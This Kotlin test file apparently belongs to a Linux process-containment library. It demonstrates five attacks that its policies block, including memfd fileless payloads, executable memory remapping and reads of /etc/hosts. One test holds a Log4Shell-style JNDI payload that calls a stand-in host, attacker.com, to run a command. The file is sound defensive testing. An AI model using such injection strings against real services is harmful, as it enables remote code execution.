package demo
import io.mazewall.enforcer.api.ContainmentViolationEvidence
import io.mazewall.enforcer.api.ContainmentViolationException
import io.mazewall.enforcer.api.Policy
import io.mazewall.enforcer.api.ProcessPolicyBuilder
import io.mazewall.enforcer.api.execution.DomainLimits
import io.mazewall.enforcer.diagnostics.ContainmentViolationDetector
import io.mazewall.ffi.NativeConstants
import io.mazewall.ffi.memory.ConfinedSegment
import io.mazewall.platform.engine.LinuxNative
import io.mazewall.platform.lifecycle.MazewallInternal
import io.mazewall.platform.syscall.Arch
import io.mazewall.platform.syscall.Syscall
import io.mazewall.platform.syscall.NativeArg
import org.junit.jupiter.api.Test
import java.io.File
import java.lang.foreign.Arena
import java.util.concurrent.Callable
import java.util.concurrent.ExecutionException
import java.util.concurrent.TimeUnit
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertTrue

class ProtectionDemonstrationTest {
    @Test
    fun `non-permission native error is not authenticated containment`() {
        val result = authenticateNativeDenial(NativeConstants.EINVAL)

        assertTrue(result is ScenarioOutcome.InfrastructureFailure)
    }

    @Test
    fun `permission native errors are authenticated containment`() {
        assertTrue(authenticateNativeDenial(NativeConstants.EPERM) is ScenarioOutcome.Denied)
        assertTrue(authenticateNativeDenial(NativeConstants.EACCES) is ScenarioOutcome.Denied)
    }

    @Test
    fun `Attack 1 - Classic Shell Execution Protected`() {
        val osName = System.getProperty("os.name")
        if (!osName.equals("Linux", ignoreCase = true)) return
        if (!io.mazewall.enforcer.api.Platform
            .isSupported()
        ) {
                return
            }

        io.mazewall.enforcer.api.IsolatedProcessTester
            .runIsolatedMethod(javaClass.name, "protectedShellBody")
    }

    fun protectedShellBody() {
        DemoFixture.create("protected-shell").use { fixture ->
            val payload = "\${jndi:ldap://attacker.com/Exploit?cmd=touch,${fixture.marker.absolutePath}}"

            val ex = assertFailsWith<ContainmentViolationException> { SafeRunner.run(payload) }

            assertEquals(
                ContainmentViolationEvidence.INFERRED_PERMISSION_FAILURE,
                ContainmentViolationDetector.diagnose(ex)?.evidence,
                "Expected an inferred permission failure, got: ${ex.cause}",
            )

            assertFalse(fixture.marker.exists(), "Exploit marker should NOT exist")
        }
    }

    @Test
    fun `Attack 2 - Fileless Payload Creation Protected`() {
        val osName = System.getProperty("os.name")
        if (!osName.equals("Linux", ignoreCase = true)) return
        if (!io.mazewall.enforcer.api.Platform
            .isSupported()
        ) {
                return
            }

        io.mazewall.enforcer.api.IsolatedProcessTester
            .runIsolatedMethod(javaClass.name, "protectedMemfdBody")
    }

    fun protectedMemfdBody() {
        OwnedDemoRuntime.run(ProcessPolicyBuilder.denyList().blockProcessCreation().build()) { runtime ->
            val domain = runtime.prepare(ProcessPolicyBuilder.denyList().blockProcessCreation().build(), DomainLimits(1, 1))
            OwnedDemoRuntime.await(
                runtime.submit(
                    domain,
                    Callable {
                    val arch = Arch.current()
                    Arena.ofConfined().use { arena ->
                        val name = arena.allocateFrom("test_memfd_protected")
                        val res =
                        LinuxNative.raw.syscall(
                            arch[Syscall.MEMFD_CREATE].toLong(),
                            io.mazewall.platform.syscall.NativeArg
                                .MemoryArg(ConfinedSegment(name)),
                            io.mazewall.platform.syscall.NativeArg.NullArg,
                        )

                        assertTrue(res is LinuxNative.SyscallResult.Error, "memfd_create should be blocked by NO_EXEC")
                        assertEquals(NativeConstants.EPERM, res.errno)
                    }
                },
                ),
            )
        }
    }

    @Test
    fun `Attack 3 - Shellcode and Memory Pivoting Protected`() {
        val osName = System.getProperty("os.name")
        if (!osName.equals("Linux", ignoreCase = true)) return
        if (!io.mazewall.enforcer.api.Platform
            .isSupported()
        ) {
                return
            }

        io.mazewall.enforcer.api.IsolatedProcessTester
            .runIsolatedMethod(javaClass.name, "protectedMappingBody")
    }

    fun protectedMappingBody() {
        OwnedDemoRuntime.run(ProcessPolicyBuilder.denyList().blockProcessCreation().build()) { runtime ->
            val domain = runtime.prepare(ProcessPolicyBuilder.denyList().denyExecutableMappings().build(), DomainLimits(1, 1))
            val outcome =
                OwnedDemoRuntime.await(
                    runtime.submit(
                        domain,
                        Callable<ScenarioOutcome> {
                        val arch = Arch.current()
                        val pageSize = 4096L
                        val mapping =
                            LinuxNative.raw.syscall(
                                arch[Syscall.MMAP].toLong(),
                                NativeArg.NullArg,
                                NativeArg.LongArg(pageSize),
                                NativeArg.IntArg(PROT_READ or PROT_WRITE),
                                NativeArg.IntArg(MAP_PRIVATE or MAP_ANONYMOUS),
                                NativeArg.IntArg(-1),
                                NativeArg.LongArg(0L),
                            )
                        val address =
                            when (mapping) {
                                is LinuxNative.SyscallResult.Success -> mapping.value
                                is LinuxNative.SyscallResult.Error -> mapping.throwErrno("mmap")
                            }
                        try {
                            when (
                                val protection =
                                    LinuxNative.raw.syscall(
                                        arch[Syscall.MPROTECT].toLong(),
                                        NativeArg.LongArg(address),
                                        NativeArg.LongArg(pageSize),
                                        NativeArg.IntArg(PROT_READ or PROT_EXEC),
                                    )
                            ) {
                                is LinuxNative.SyscallResult.Success -> ScenarioOutcome.Completed("mprotect(PROT_EXEC) succeeded")
                                is LinuxNative.SyscallResult.Error -> {
                                    val errno = protection.errno
                                    authenticateNativeDenial(errno)
                                }
                            }
                        } finally {
                            LinuxNative.raw
                                .syscall(
                                    arch[Syscall.MUNMAP].toLong(),
                                    NativeArg.LongArg(address),
                                    NativeArg.LongArg(pageSize),
                                ).getOrThrow("munmap")
                        }
                    },
                    ),
                )
            assertTrue(outcome is ScenarioOutcome.Denied, "Expected authenticated EPERM/EACCES, got $outcome")
        }
    }

    @Test
    fun `Attack 4 - Path Traversal Protected`() {
        val osName = System.getProperty("os.name")
        if (!osName.equals("Linux", ignoreCase = true)) return
        if (!io.mazewall.enforcer.api.Platform
            .isSupported()
        ) {
                return
            }

        io.mazewall.enforcer.api.IsolatedProcessTester
            .runIsolatedMethod(javaClass.name, "protectedTraversalBody")
    }

    fun protectedTraversalBody() {
        // PURE_COMPUTE includes PURE_COMPUTE_UNSAFE and blocks OPENAT, and automatically enables Landlock
        OwnedDemoRuntime.run(ProcessPolicyBuilder.denyList().blockProcessCreation().build()) { runtime ->
            val domain = runtime.prepare(Policy.PURE_COMPUTE, DomainLimits(1, 1))
            assertFailsWith<ExecutionException> {
                runtime
                    .submit(
                        domain,
                        Callable {
                        File("/etc/hosts").readText()
                    },
                    ).result()
                    .toCompletableFuture()
                    .get(10, TimeUnit.SECONDS)
            }.let { e ->
                assertEquals(ContainmentViolationEvidence.INFERRED_PERMISSION_FAILURE, ContainmentViolationDetector.diagnose(e)?.evidence)
            }
        }
    }

    @Test
    fun `Attack 5 - synchronous native open protected`() {
        val osName = System.getProperty("os.name")
        if (!osName.equals("Linux", ignoreCase = true)) return
        if (!io.mazewall.enforcer.api.Platform
            .isSupported()
        ) {
                return
            }

        io.mazewall.enforcer.api.IsolatedProcessTester
            .runIsolatedMethod(javaClass.name, "protectedNativeOpenBody")
    }

    @OptIn(MazewallInternal::class)
    fun protectedNativeOpenBody() {
        // PURE_COMPUTE uses PURE_COMPUTE_UNSAFE and automatically enables Landlock
        OwnedDemoRuntime.run(ProcessPolicyBuilder.denyList().blockProcessCreation().build()) { runtime ->
            val domain = runtime.prepare(Policy.PURE_COMPUTE, DomainLimits(1, 1))
            OwnedDemoRuntime.await(
                runtime.submit(
                    domain,
                    Callable {
                    Arena.ofConfined().use { arena ->
                        val openResult =
                        LinuxNative.fileSystem.open(
                            ConfinedSegment(arena.allocateFrom("/etc/hosts")),
                            io.mazewall.platform.lifecycle
                                .OpenFlags(0), // O_RDONLY
                        )

                        // If Landlock restricts the path, open returns -1 and errno is EACCES (13)
                        assertTrue(openResult is LinuxNative.SyscallResult.Error, "open of /etc/hosts should fail under Landlock")
                        val errno = openResult.errno
                        assertTrue(
                            errno == 1 || errno == 13,
                            "Expected EPERM (1) or EACCES (13), got: $errno",
                        )
                    }
                },
                ),
            )
        }
    }

    private companion object {
        const val PROT_READ = 0x1
        const val PROT_WRITE = 0x2
        const val PROT_EXEC = 0x4
        const val MAP_PRIVATE = 0x02
        const val MAP_ANONYMOUS = 0x20
    }
}
